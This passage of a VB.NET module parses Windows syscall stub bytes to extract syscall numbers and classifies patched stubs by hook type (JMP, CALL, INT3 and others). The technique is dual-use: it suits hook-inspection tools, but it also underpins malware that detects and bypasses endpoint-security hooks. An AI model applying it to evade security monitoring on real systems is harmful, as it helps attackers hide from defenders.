        ' SSN-ascending is the natural table order; -1s (unparseable) sink to the bottom.
        Return deduped.OrderBy(Function(r) If(r.Ssn = -1, Integer.MaxValue, r.Ssn)) _
                      .ThenBy(Function(r) r.Name, StringComparer.Ordinal) _
                      .ToList()
    End Function

    ' Canonical syscall stub prologues (Win7-Win11):
    '   x64 native:  4C 8B D1  B8 XX XX XX XX      mov r10,rcx ; mov eax,SSN
    '   x86 native:  B8 XX XX XX XX  ...           mov eax,SSN
    '   Wow64 x86:   B8 XX XX XX XX  BA ...        mov eax,SSN ; mov edx,Wow64Transition
    ' Returns the 32-bit SSN, or -1 when nothing matched.
    Public Function ExtractSyscallNumber(bytes As Byte()) As Integer
        If bytes Is Nothing OrElse bytes.Length < 5 Then Return -1

        ' x64 canonical
        If bytes.Length >= 8 AndAlso
           bytes(0) = &H4C AndAlso bytes(1) = &H8B AndAlso bytes(2) = &HD1 AndAlso bytes(3) = &HB8 Then
            Return BitConverter.ToInt32(bytes, 4)
        End If

        ' x86 native / Wow64: bare "mov eax, imm32"
        If bytes(0) = &HB8 Then Return BitConverter.ToInt32(bytes, 1)

        Return -1
    End Function

    ' Named separately from DetectHookType because a syscall stub is never
    ' "Clean" here — this is only called when ExtractSyscallNumber has already
    ' failed to parse a canonical prologue, so anything else IS a modification.
    Private Function DetectSyscallHookType(bytes As Byte()) As String
        If bytes Is Nothing OrElse bytes.Length < 1 Then Return "Unknown"
        If bytes(0) = &HE9 Then Return "JMP32"
        If bytes(0) = &HEB Then Return "JMP8"
        If bytes.Length >= 2 AndAlso bytes(0) = &HFF AndAlso bytes(1) = &H25 Then Return "JMP-Indirect"
        If bytes(0) = &HE8 Then Return "CALL"
        If bytes.Length >= 12 AndAlso bytes(0) = &H48 AndAlso bytes(1) = &HB8 AndAlso
           bytes(10) = &HFF AndAlso bytes(11) = &HE0 Then Return "MOVABS-JMP"
        If bytes(0) = &HCC Then Return "INT3"
        Return "Modified"
    End Function
End Module
